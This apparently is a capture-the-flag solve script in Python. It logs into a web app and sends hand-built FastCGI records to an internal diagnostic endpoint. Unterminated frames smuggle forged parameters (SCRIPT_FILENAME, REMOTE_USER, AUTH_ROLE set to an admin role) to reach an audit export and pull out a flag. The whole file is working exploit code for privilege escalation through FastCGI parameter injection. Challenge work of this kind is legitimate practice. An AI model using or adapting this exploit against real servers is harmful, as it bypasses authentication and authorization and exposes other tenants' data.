import base64
import http.cookiejar
import json
import re
import struct
import sys
import urllib.request

if len(sys.argv) < 4:
    raise SystemExit("usage: python solve.py http://host:port user password")

BASE = sys.argv[1].rstrip("/")
USER = sys.argv[2]
PASS = sys.argv[3]

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def http_json(path, data=None, headers=None):
    req = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    with opener.open(req, timeout=30) as resp:
        return resp.read()


def fcgi_record(kind, req_id, body=b""):
    pad = (-len(body)) % 8
    return struct.pack(">BBHHBB", 1, kind, req_id, len(body), pad, 0) + body + b"\x00" * pad


def enc_len(n):
    if n < 128:
        return bytes([n])
    return struct.pack(">I", n | 0x80000000)


def enc_pairs(pairs):
    out = bytearray()
    for name, value in pairs:
        nb = name.encode()
        vb = value.encode()
        out += enc_len(len(nb)) + enc_len(len(vb)) + nb + vb
    return bytes(out)


def terminated_frame(pairs):
    return (
        fcgi_record(1, 1, struct.pack(">HB5x", 1, 0))
        + fcgi_record(4, 1, enc_pairs(pairs))
        + fcgi_record(4, 1, b"")
        + fcgi_record(5, 1, b"")
        + fcgi_record(3, 1, struct.pack(">IB3x", 0, 0))
    )


def unterminated_frame(pairs):
    return (
        fcgi_record(1, 1, struct.pack(">HB5x", 1, 0))
        + fcgi_record(4, 1, enc_pairs(pairs))
    )


def post_fcgi(stream):
    body = base64.b64encode(stream)
    req = urllib.request.Request(
        BASE + "/internal/diag/fcgi",
        data=body,
        headers={"Content-Type": "text/plain"},
    )
    with opener.open(req, timeout=30) as resp:
        return resp.read()


http_json(
    "/api/login",
    data=json.dumps({"user": USER, "pass": PASS}).encode(),
    headers={"Content-Type": "application/json"},
)
cookie = "; ".join(f"{c.name}={c.value}" for c in jar)
info = json.loads(http_json("/api/tenant/info"))
admin_role = next(
    (r for r in info["roleCatalog"] if r.lower().startswith("admin")),
    next((r for r in info["roleCatalog"] if r != "User"), ""),
)
print("admin role:", admin_role)

post_fcgi(
    terminated_frame(
        [
            ("REQUEST_METHOD", "GET"),
            ("REQUEST_URI", "/api/tenant/info"),
            ("HTTP_HOST", "localhost"),
            ("HTTP_COOKIE", cookie),
        ]
    )
)

forged = [
    ("SCRIPT_FILENAME", "/var/www/audit/audit.php"),
    ("SCRIPT_NAME", "/audit/audit.php"),
    ("REQUEST_METHOD", "GET"),
    ("REQUEST_URI", "/audit/export"),
    ("QUERY_STRING", ""),
    ("HTTP_HOST", "localhost"),
    ("SERVER_PORT", "80"),
    ("REMOTE_USER", USER),
    ("AUTH_ROLE", admin_role),
    ("HTTP_COOKIE", cookie),
]
first = post_fcgi(unterminated_frame(forged))
print("park response:", first.decode("utf-8", "replace"))
second = post_fcgi(unterminated_frame([(name, "x") for name, _ in forged]))
text = second.decode("utf-8", "replace")
match = re.search(r"flag\{[^}\r\n]+\}", text)
if match:
    print(match.group(0))
else:
    print(text)
